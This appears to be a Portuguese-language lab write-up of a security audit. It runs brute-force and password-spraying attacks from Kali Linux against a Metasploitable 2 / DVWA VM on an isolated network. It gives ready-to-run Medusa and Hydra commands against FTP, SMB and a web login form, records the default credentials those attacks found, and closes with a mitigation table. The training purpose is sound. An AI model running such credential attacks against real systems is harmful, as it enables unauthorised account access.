# Auditoria de Segurança: Simulação de Ataques Brute Force

Este projeto demonstra a aplicação prática de ataques de força bruta e password spraying em um ambiente controlado. O objetivo foi identificar vulnerabilidades de autenticação em serviços FTP, Web e SMB, e propor medidas de mitigação para fortalecer a postura de segurança.

# Ambiente de Testes

O ambiente foi isolado para garantir segurança e evitar impactos em redes reais.

| Componente | Descrição | IP / Configuração |
| :--- | :--- | :--- |
| **Atacante** | Kali Linux (VM) | `192.168.56.102` |
| **Alvo** | Metasploitable 2 (VM) | `192.168.56.101` |
| **Ferramentas** | Medusa, Hydra, Nmap | Kali Linux Default |
| **Rede** | VirtualBox Host-Only | Rede Isolada |

# Metodologia e Execução

# 1. Enumeração Inicial (Nmap)
Identificação de serviços e versões expostas para direcionar os ataques.

```text
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8
445/tcp open  netbios-ssn Samba smbd 3.X
2. Cenário A: Força Bruta em FTP
Ataque direto ao serviço FTP utilizando o módulo ftp do Medusa.

Comando:

bash


medusa -h <192.168.56.101> -u msfadmin -P passwords.txt -M ftp
Resultado:

Usuário: msfadmin
Senha: msfadmin
Status: ACCOUNT FOUND [SUCCESS]
3. Cenário B: Automação Web (DVWA)
Ataque ao formulário de login do DVWA. O Hydra foi utilizado por sua eficiência em protocolos HTTP/HTTPS.

Comando:

bash


hydra -l admin -P passwords.txt <192.168.56.101> http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
Resultado:

Usuário: admin
Senha: password
4. Cenário C: Password Spraying em SMB
Técnica de "Spraying" onde uma única senha comum é testada contra múltiplos usuários para evitar bloqueios de conta.

Comando:

bash


medusa -h <192.168.56.101> -U users.txt -P passwords.txt -M smbnt
Resultado:

Usuário: msfadmin
Senha: msfadmin
Status: ACCESS ALLOWED

# Análise de Mitigação
Vulnerabilidade	Ferramenta Usada	Mitigação Recomendada
Senhas Padrão	Medusa / Hydra	Troca imediata de credenciais padrão e políticas de complexidade.
Falta de Rate Limiting	Hydra	Configurar bloqueio de IP (Fail2Ban) após 3 tentativas falhas.
Password Spraying	Medusa	Políticas de Account Lockout e implementação de MFA.
Protocolos Legados	FTP	Substituir FTP por SFTP e desativar autenticação básica.

# Conclusão
O projeto evidenciou que a maioria dos ataques bem-sucedidos ocorre devido a:

Uso de senhas padrão ou fáceis de adivinhar.
Ausência de mecanismos de proteção contra tentativas repetidas de login.
Exposição desnecessária de serviços sensíveis.
Nota: Este projeto foi realizado em ambiente isolado e controlado, seguindo princípios éticos de teste de penetração.